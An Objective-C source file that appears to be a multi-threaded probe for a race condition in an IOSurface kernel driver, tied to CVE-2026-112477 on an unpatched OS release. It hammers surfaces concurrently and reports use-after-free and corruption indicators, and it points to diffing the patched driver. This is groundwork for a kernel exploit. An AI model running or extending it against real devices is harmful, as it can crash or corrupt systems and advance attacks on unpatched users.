#import <Foundation/Foundation.h>
#import <IOSurface/IOSurfaceRef.h>
#import <os/log.h>
#import <pthread.h>
#import <mach/mach_time.h>
#import <IOKit/IOReturn.h>
#include "iosurface_race.h"
#include "sptm_compat.h"

// CVE-2026-112477 — IOSurface Race Condition
//
// Multi-threaded probing for missing locks in IOSurface kernel driver.
// The 27.2 fix was "improved locking" — meaning 27.0.1 has window(s)
// where concurrent operations on the same surface can corrupt state.
//
// Detection: property readback mismatch, NULL dereference survived,
// or unexpected IOSurfaceGetID() changes = UAF indicator.

#define RLOG(r, fmt, ...) do { \
    SPTM_LOG("[RACE] " fmt, ##__VA_ARGS__); \
    if ((r)->logbuf_len < RACE_LOG_SIZE - 1) { \
        int _n = snprintf((r)->logbuf + (r)->logbuf_len, \
                          RACE_LOG_SIZE - (size_t)(r)->logbuf_len, \
                          "[RACE] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _avail = (int)(RACE_LOG_SIZE - 1 - (size_t)(r)->logbuf_len); \
            (r)->logbuf_len += (_n < _avail) ? _n : _avail; \
        } \
    } \
} while (0)

static uint64_t time_ms(void) {
    return clock_gettime_nsec_np(CLOCK_MONOTONIC) / 1000000ULL;
}

#pragma mark - Shared State

static volatile bool g_race_running = false;
static volatile int g_anomaly_count = 0;
static volatile int g_null_count = 0;
static volatile int g_prop_mismatch = 0;

static IOSurfaceRef g_pool[RACE_SURFACE_POOL];
static pthread_mutex_t g_pool_lock = PTHREAD_MUTEX_INITIALIZER;

#pragma mark - Surface Helpers

static NSDictionary *basic_props(void) {
    return @{
        (id)kIOSurfaceWidth:          @(64),
        (id)kIOSurfaceHeight:         @(64),
        (id)kIOSurfaceBytesPerRow:    @(256),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:    @((uint32_t)'BGRA'),
    };
}

static IOSurfaceRef create_surface(void) {
    return IOSurfaceCreate((__bridge CFDictionaryRef)basic_props());
}

#pragma mark - Race Mode: Create/Destroy

typedef struct {
    int thread_id;
    iosurface_race_result_t *result;
    int iterations;
} race_thread_ctx_t;

static void *race_create_destroy(void *arg) {
    race_thread_ctx_t *ctx = (race_thread_ctx_t *)arg;
    int tid = ctx->thread_id;

    while (g_race_running) {
        int slot = (tid * 7 + rand()) % RACE_SURFACE_POOL;

        pthread_mutex_lock(&g_pool_lock);
        IOSurfaceRef old = g_pool[slot];
        g_pool[slot] = NULL;
        pthread_mutex_unlock(&g_pool_lock);

        if (old) {
            // Race window: another thread might be using this surface
            uint32_t id_before = IOSurfaceGetID(old);
            CFRelease(old);

            // Create replacement
            IOSurfaceRef fresh = create_surface();
            if (!fresh) {
                __sync_fetch_and_add(&g_null_count, 1);
            } else {
                uint32_t id_after = IOSurfaceGetID(fresh);
                // If IDs match old surface, potential reallocation into same slot
                if (id_after == id_before && id_before != 0) {
                    __sync_fetch_and_add(&g_anomaly_count, 1);
                }

                pthread_mutex_lock(&g_pool_lock);
                IOSurfaceRef existing = g_pool[slot];
                g_pool[slot] = fresh;
                pthread_mutex_unlock(&g_pool_lock);

                if (existing) CFRelease(existing);
            }
        } else {
            IOSurfaceRef fresh = create_surface();
            if (fresh) {
                pthread_mutex_lock(&g_pool_lock);
                IOSurfaceRef existing = g_pool[slot];
                g_pool[slot] = fresh;
                pthread_mutex_unlock(&g_pool_lock);

                if (existing) CFRelease(existing);
            } else {
                __sync_fetch_and_add(&g_null_count, 1);
            }
        }

        ctx->iterations++;
    }

    return NULL;
}

#pragma mark - Race Mode: Property Set/Get

static void *race_prop_set(void *arg) {
    race_thread_ctx_t *ctx = (race_thread_ctx_t *)arg;

    uint32_t counter = 0;
    while (g_race_running) {
        int slot = rand() % RACE_SURFACE_POOL;

        pthread_mutex_lock(&g_pool_lock);
        IOSurfaceRef s = g_pool[slot];
        if (s) CFRetain(s);
        pthread_mutex_unlock(&g_pool_lock);

        if (!s) { ctx->iterations++; continue; }

        // Set a property without lock — racing with get/release
        counter++;
        NSData *data = [NSData dataWithBytes:&counter length:sizeof(counter)];
        IOSurfaceSetValue(s, CFSTR("race_prop"), (__bridge CFTypeRef)data);

        CFRelease(s);
        ctx->iterations++;
    }
    return NULL;
}

static void *race_prop_get(void *arg) {
    race_thread_ctx_t *ctx = (race_thread_ctx_t *)arg;

    while (g_race_running) {
        int slot = rand() % RACE_SURFACE_POOL;

        pthread_mutex_lock(&g_pool_lock);
        IOSurfaceRef s = g_pool[slot];
        if (s) CFRetain(s);
        pthread_mutex_unlock(&g_pool_lock);

        if (!s) { ctx->iterations++; continue; }

        // Get property — racing with set/release
        NSData *data = (__bridge_transfer NSData *)IOSurfaceCopyValue(
            s, CFSTR("race_prop"));

        if (data && [data length] == sizeof(uint32_t)) {
            uint32_t val;
            memcpy(&val, [data bytes], sizeof(val));
            // Sanity: counter should be > 0 and < some reasonable max
            if (val == 0 || val > 10000000) {
                __sync_fetch_and_add(&g_prop_mismatch, 1);
            }
        }

        CFRelease(s);
        ctx->iterations++;
    }
    return NULL;
}

#pragma mark - Race Mode: Lock/Unlock

static void *race_lock_unlock(void *arg) {
    race_thread_ctx_t *ctx = (race_thread_ctx_t *)arg;
    int tid = ctx->thread_id;

    while (g_race_running) {
        int slot = rand() % RACE_SURFACE_POOL;

        pthread_mutex_lock(&g_pool_lock);
        IOSurfaceRef s = g_pool[slot];
        if (s) CFRetain(s);
        pthread_mutex_unlock(&g_pool_lock);

        if (!s) { ctx->iterations++; continue; }

        // Concurrent lock/unlock — the race window Apple fixed
        if (tid & 1) {
            kern_return_t kr = IOSurfaceLock(s, kIOSurfaceLockReadOnly, NULL);
            if (kr == kIOReturnSuccess) {
                // Read base address while locked
                void *base = IOSurfaceGetBaseAddress(s);
                size_t alloc = IOSurfaceGetAllocSize(s);
                (void)base; (void)alloc;
                IOSurfaceUnlock(s, kIOSurfaceLockReadOnly, NULL);
            }
        } else {
            kern_return_t kr = IOSurfaceLock(s, 0, NULL);
            if (kr == kIOReturnSuccess) {
                void *base = IOSurfaceGetBaseAddress(s);
                if (base) {
                    // Write canary while another thread might be unlocking
                    memset(base, 0xCC, 16);
                }
                IOSurfaceUnlock(s, 0, NULL);
            }
        }

        CFRelease(s);
        ctx->iterations++;
    }
    return NULL;
}

#pragma mark - Public API

bool iosurface_race_preflight(void) {
    IOSurfaceRef s = create_surface();
    if (!s) return false;
    uint32_t sid = IOSurfaceGetID(s);
    CFRelease(s);
    return sid > 0;
}

void iosurface_race_probe(race_mode_t mode, iosurface_race_result_t *result) {
    memset(result, 0, sizeof(*result));

    RLOG(result, "=== CVE-2026-112477 IOSurface Race Probe ===");
    RLOG(result, "mode=%d threads=%d pool=%d",
         mode, RACE_THREAD_COUNT, RACE_SURFACE_POOL);

    // Preflight
    if (!iosurface_race_preflight()) {
        RLOG(result, "PREFLIGHT FAILED — IOSurfaceCreate returns NULL");
        RLOG(result, "  Try rebooting device (memory pressure may block creation)");
        return;
    }
    RLOG(result, "preflight OK — IOSurface creation works");

    // Seed pool
    g_anomaly_count = 0;
    g_null_count = 0;
    g_prop_mismatch = 0;
    memset(g_pool, 0, sizeof(g_pool));

    for (int i = 0; i < RACE_SURFACE_POOL; i++) {
        g_pool[i] = create_surface();
        if (!g_pool[i]) {
            RLOG(result, "pool creation failed at index %d", i);
            break;
        }
    }

    // Spawn race threads
    pthread_t threads[RACE_THREAD_COUNT * 2];
    race_thread_ctx_t ctxs[RACE_THREAD_COUNT * 2];
    int n_threads = 0;

    g_race_running = true;
    uint64_t t0 = time_ms();

    switch (mode) {
    case RACE_MODE_CREATE_DESTROY:
        for (int i = 0; i < RACE_THREAD_COUNT; i++) {
            ctxs[n_threads] = (race_thread_ctx_t){ i, result, 0 };
            pthread_create(&threads[n_threads], NULL, race_create_destroy, &ctxs[n_threads]);
            n_threads++;
        }
        break;

    case RACE_MODE_PROP_SET_GET:
        for (int i = 0; i < RACE_THREAD_COUNT / 2; i++) {
            ctxs[n_threads] = (race_thread_ctx_t){ i, result, 0 };
            pthread_create(&threads[n_threads], NULL, race_prop_set, &ctxs[n_threads]);
            n_threads++;
        }
        for (int i = 0; i < RACE_THREAD_COUNT / 2; i++) {
            ctxs[n_threads] = (race_thread_ctx_t){ i + RACE_THREAD_COUNT, result, 0 };
            pthread_create(&threads[n_threads], NULL, race_prop_get, &ctxs[n_threads]);
            n_threads++;
        }
        break;

    case RACE_MODE_LOCK_UNLOCK:
        for (int i = 0; i < RACE_THREAD_COUNT; i++) {
            ctxs[n_threads] = (race_thread_ctx_t){ i, result, 0 };
            pthread_create(&threads[n_threads], NULL, race_lock_unlock, &ctxs[n_threads]);
            n_threads++;
        }
        break;

    case RACE_MODE_ALL:
        // Mix of all modes
        ctxs[n_threads] = (race_thread_ctx_t){ 0, result, 0 };
        pthread_create(&threads[n_threads], NULL, race_create_destroy, &ctxs[n_threads]);
        n_threads++;

        ctxs[n_threads] = (race_thread_ctx_t){ 1, result, 0 };
        pthread_create(&threads[n_threads], NULL, race_prop_set, &ctxs[n_threads]);
        n_threads++;

        ctxs[n_threads] = (race_thread_ctx_t){ 2, result, 0 };
        pthread_create(&threads[n_threads], NULL, race_prop_get, &ctxs[n_threads]);
        n_threads++;

        ctxs[n_threads] = (race_thread_ctx_t){ 3, result, 0 };
        pthread_create(&threads[n_threads], NULL, race_lock_unlock, &ctxs[n_threads]);
        n_threads++;
        break;
    }

    // Run for a fixed duration (5 seconds)
    usleep(5000000);
    g_race_running = false;

    for (int i = 0; i < n_threads; i++) {
        pthread_join(threads[i], NULL);
    }

    uint64_t elapsed = time_ms() - t0;
    result->elapsed_ms = elapsed;

    // Collect results
    int total_iters = 0;
    for (int i = 0; i < n_threads; i++) {
        total_iters += ctxs[i].iterations;
    }
    result->iterations_run = total_iters;
    result->anomalies = g_anomaly_count;
    result->null_surfaces = g_null_count;
    result->property_mismatches = g_prop_mismatch;

    // Detect race indicators
    result->inconsistency_detected = (g_prop_mismatch > 0);
    result->race_detected = (g_anomaly_count > 0 || g_prop_mismatch > 0);
    result->crash_survived = true;

    RLOG(result, "--- RESULTS ---");
    RLOG(result, "elapsed=%llu ms, iterations=%d (%d ops/sec)",
         (unsigned long long)elapsed, total_iters,
         elapsed > 0 ? (int)((uint64_t)total_iters * 1000 / elapsed) : 0);
    RLOG(result, "anomalies=%d null_surfaces=%d prop_mismatches=%d",
         g_anomaly_count, g_null_count, g_prop_mismatch);

    if (result->race_detected) {
        RLOG(result, "*** RACE CONDITION INDICATORS DETECTED ***");
        if (g_anomaly_count > 0)
            RLOG(result, "  ID reuse: %d (possible UAF — freed surface reallocated into same ID)", g_anomaly_count);
        if (g_prop_mismatch > 0)
            RLOG(result, "  Prop mismatch: %d (concurrent set/get corruption)", g_prop_mismatch);
    } else {
        RLOG(result, "No race indicators — try:");
        RLOG(result, "  1. More iterations (increase RACE_ITERATIONS)");
        RLOG(result, "  2. Higher thread count (increase RACE_THREAD_COUNT)");
        RLOG(result, "  3. Different mode (RACE_MODE_ALL covers all patterns)");
        RLOG(result, "  4. Binary diff IOSurface.kext 27.0.1 vs 27.2 for the exact function");
    }

    // Cleanup pool
    for (int i = 0; i < RACE_SURFACE_POOL; i++) {
        if (g_pool[i]) {
            CFRelease(g_pool[i]);
            g_pool[i] = NULL;
        }
    }

    RLOG(result, "=== IOSurface Race Probe complete ===");
}
